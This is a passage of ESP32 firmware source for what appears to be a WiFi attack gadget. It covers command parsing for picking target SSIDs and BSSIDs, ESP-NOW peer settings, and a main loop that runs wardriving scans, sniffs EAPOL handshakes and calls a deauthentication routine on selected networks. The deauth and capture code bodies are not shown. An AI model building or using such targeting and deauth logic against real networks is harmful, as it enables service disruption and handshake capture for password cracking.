    setTargetSsidsFromCsv(ssids);
    targetBSSIDSet = false; targetBSSIDCount = 0;
    if (targetSSIDSet) setChannelsFromRefScanForSsidList();
    if (framed) ack("ssid=" + ssids);
    else { outPrint("Target SSID: "); outPrintln(targetSSIDSet ? ssids : "(none)"); }
    saveState(); return;
  }
  if (upper.startsWith("TARGET BSSID ")) {
    String mac = cmd.substring(13); mac.trim();
    if (parseMac(mac, targetBSSID)) {
      targetBSSIDSet = true; targetBSSIDCount = 0;
      setChannelsFromRefScanForBssid(targetBSSID);
      ack("ok"); if (!framed) outPrintln("Target BSSID set.");
      saveState();
    } else err("BAD_MAC", "format");
    return;
  }
  if (upper.startsWith("TARGET INDEX ")) {
    String list = cmd.substring(13); list.replace(" ", "");
    targetBSSIDCount = 0;
    targetSSIDSet = targetBSSIDSet = false;
    activeChannelCount = 0; channelIndex = 0;
    while (list.length() > 0) {
      int    comma    = list.indexOf(',');
      String tok      = (comma >= 0) ? list.substring(0, comma) : list;
      list            = (comma >= 0) ? list.substring(comma + 1) : "";
      int    dash     = tok.indexOf('-');
      int    startIdx = tok.toInt(), endIdx = startIdx;
      if (dash >= 0) { startIdx = tok.substring(0, dash).toInt(); endIdx = tok.substring(dash+1).toInt(); }
      if (endIdx < startIdx) { int t = startIdx; startIdx = endIdx; endIdx = t; }
      for (int idx = startIdx; idx <= endIdx; ++idx) {
        if (idx < 0 || (size_t)idx >= refScanCount) continue;
        const ApInfo &ap = refScan[idx];
        bool dup = false;
        for (size_t i = 0; i < targetBSSIDCount; ++i)
          if (!memcmp(targetBSSIDList[i], ap.bssid, 6)) dup = true;
        if (!dup && targetBSSIDCount < MAX_TARGET_BSSIDS)
          memcpy(targetBSSIDList[targetBSSIDCount++], ap.bssid, 6);
        addActiveChannel(ap.channel);
      }
    }
    if (targetBSSIDCount == 0) err("BAD_INDEX", "use SCAN ALL");
    else { updateBandModeFromActiveChannels(); ack("count=" + String(targetBSSIDCount)); saveState(); }
    return;
  }

  // ESPNOW
  if (upper.startsWith("ESPNOW ") || (framed && frame.type.equalsIgnoreCase("ESPNOW"))) {
    String sub = framed
      ? payloadGet(frame.payload, "sub")
      : cmd.substring(7, cmd.indexOf(' ', 7) < 0 ? cmd.length() : cmd.indexOf(' ', 7));
    sub.trim(); sub.toUpperCase();
    if (sub == "PEER") {
      String mac = framed ? payloadGet(frame.payload, "mac") : cmd.substring(cmd.lastIndexOf(' ') + 1);
      mac.trim();
      if (parseMac(mac, espNowPeerMac)) { espNowReady = false; gWardStateEpoch++; ack("peer=" + mac); }
      else err("BAD_MAC", "format");
      return;
    }
    if (sub == "CH") {
      espNowChannel = 1; espNowReady = false; gWardStateEpoch++;
      ack("ch=" + String(espNowChannel)); return;
    }
    if (sub == "INFO") {
      char buf[18];
      sprintf(buf, "%02X:%02X:%02X:%02X:%02X:%02X",
              espNowPeerMac[0], espNowPeerMac[1], espNowPeerMac[2],
              espNowPeerMac[3], espNowPeerMac[4], espNowPeerMac[5]);
      outPrint("ESP-NOW peer: "); outPrintln(buf);
      outPrint("channel: ");      outPrintln((int)espNowChannel);
      outPrintln("note: tx_forced_ch1");
      ack("ok"); return;
    }
    err("BAD_SUB", "PEER/CH/INFO"); return;
  }

  outPrintln("Unknown command. Type HELP.");
}

static void readSerialLines() {
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n') {
      handleCommand(serialLineUsb, ORIGIN_USB);
      serialLineUsb = "";
    } else if (c != '\r') {
      if (serialLineUsb.length() < kMaxSerialLineLen) {
        serialLineUsb += c;
      }
    }
  }
  while (SerialUART.available()) {
    char c = (char)SerialUART.read();
    if (c == '\n') {
      if (!serialUartDiscardLine && serialLineUart.length() > 0) {
        handleCommand(serialLineUart, ORIGIN_UART);
      }
      serialLineUart = "";
      serialUartDiscardLine = false;
    } else if (c == '\r') {
      continue;
    } else if ((uint8_t)c >= 0x20 && (uint8_t)c <= 0x7E) {
      if (!serialUartDiscardLine) {
        if (serialLineUart.length() < kMaxSerialLineLen) {
          serialLineUart += c;
        } else {
          serialUartDiscardLine = true;
          serialLineUart = "";
        }
      }
    } else {
      // Non-printable / framing noise on GPIO6: discard current line cleanly.
      serialUartDiscardLine = true;
      serialLineUart = "";
    }
  }
}


// ─────────────────────────────────────────────
// 24. SETUP / LOOP
// ─────────────────────────────────────────────
void setup() {
  Serial.begin(115200);
#if ARDUINO_USB_CDC_ON_BOOT && ARDUINO_USB_MODE
  Serial.setTxTimeoutMs(10);
#endif
  // Keep UART1 TX (GPIO7 -> ADV G6) Hi-Z input by default; listen RX (GPIO6) only.
  pinMode(TX_PIN, INPUT);
  SerialUART.begin(115200, SERIAL_8N1, RX_PIN, -1);
  uartTxAttached = false;

  WiFi.mode(WIFI_STA);
  esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
  esp_wifi_set_max_tx_power(84);

  loadState();  // Restore persisted state (or reset legacy/empty NVS via scSchema=1)

  clear_mac_history();
  clear_mac_history_deauth();

  // USB-CDC boot identity banner only (never write UART1 so GPIO7 stays Hi-Z)
  Serial.printf("PINGEQUA|boot|brand=%s|device=%s|product=%s|hw=%s|hwRev=%s|fw=%s|mac=%s\n",
                kScoutCapBrand, kScoutCapDeviceId, kScoutCapProduct,
                kScoutCapHardware, kScoutCapHwRev, kScoutCapFwVersion,
                WiFi.macAddress().c_str());
}

void loop() {
  readSerialLines();
  uartTxPollIdle();
  unsigned long now = millis();

  if ((scanRunning || manualScanPending)
      && (manualScanPending || now - t_lastScan >= scanInterval)) {
    if (wardEnabled) {
      // Wardriving: high-speed dual-band bitmap batch scan + paced ESP-NOW send.
      performWardBatchScan(true, nullptr);
      t_lastScan        = millis();
      manualScanPending = false;
    } else {
      if (sniffEnabled && !deauthEnabled) {
        if (activeChannelCount == 0) return;
        uint8_t ch = activeChannels[channelIndex];
        channelIndex = (channelIndex + 1) % activeChannelCount;
        outPrintf("SNIFF|passive|ch=%u|timeout=%lu\n",
                  (unsigned)ch, (unsigned long)sniffTimeoutMs);
        outPrintln("=== Waiting for EAPOL + Beacon ===");
        sniffOnlyOneChannel(ch);
        t_lastScan        = millis();
        manualScanPending = false;
      } else {
        performScanDeauth(deauthEnabled);
      }
    }
  }

  if (now - t_lastClear >= historyReset) {
    clear_mac_history_deauth();
    t_lastClear = now;
  }
}

